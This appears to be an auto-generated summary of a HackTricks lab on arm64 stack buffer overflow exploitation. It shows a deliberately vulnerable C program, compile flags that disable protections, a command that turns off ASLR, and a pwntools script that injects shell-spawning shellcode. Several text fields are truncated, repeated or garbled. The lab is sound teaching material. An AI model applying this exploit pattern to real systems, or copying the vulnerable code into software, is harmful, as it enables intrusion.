# Stack Shellcode - arm64

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6FFAB929E9980250`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/stack-overflow/stack-shellcode/stack-shellcode-arm64.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-shellcode/stack-shellcode-arm64.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Compile without pie, canary and nx: {% code overflow="wrap" %}

## Concept

Compile without pie, canary and nx: {% code overflow="wrap" %}

## Objective

Reproduce the documented solution for Stack Shellcode - arm64 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code&#x20;
- Code&#x20; (command 2)
- No ASLR & No canary - Stack Overflow&#x20;
- No ASLR & No canary - Stack Overflow&#x20; (command 2)

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Code&#x20;

Compile without pie, canary and nx: {% code overflow="wrap" %}

```c
#include 
#include 

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### analysis: Code&#x20; (command 2)

Compile without pie, canary and nx: {% code overflow="wrap" %}

```bash
clang -o bof bof.c -fno-stack-protector -Wno-format-security -no-pie -z execstack
```

### analysis: No ASLR  & No canary - Stack Overflow&#x20;

To stop ASLR execute: To get the offset of the bof check this link. Exploit: The only "complicated" thing to find here would be the address in the stack to call. In my case I generated the exploit with the address found using gdb, but then when exploiting it it didn't work (because the stack address changed a bit). I opened the generated core file (gdb ./bog ./core) and checked the real address of the start of the shellcode. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Tea

```bash
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

### analysis: No ASLR  & No canary - Stack Overflow&#x20; (command 2)

To stop ASLR execute: To get the offset of the bof check this link. Exploit: The only "complicated" thing to find here would be the address in the stack to call. In my case I generated the exploit with the address found using gdb, but then when exploiting it it didn't work (because the stack address changed a bit). I opened the generated core file (gdb ./bog ./core) and checked the real address of the start of the shellcode. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Tea

```python
from pwn import *

# Load the binary
binary_name = './bof'
elf = context.binary = ELF(binary_name)

# Generate shellcode
shellcode = asm(shellcraft.sh())

# Start the process
p = process(binary_name)

# Offset to return address
offset = 72

# Address in the stack after the return address
ret_address = p64(0xfffffffff1a0)

# Craft the payload
payload = b'A' * offset + ret_address + shellcode

print("Payload length: "+ str(len(payload)))

# Send the payload
p.send(payload)

# Drop to an interactive session
p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/stack-overflow/stack-shellcode/stack-shellcode-arm64.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-shellcode/stack-shellcode-arm64.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
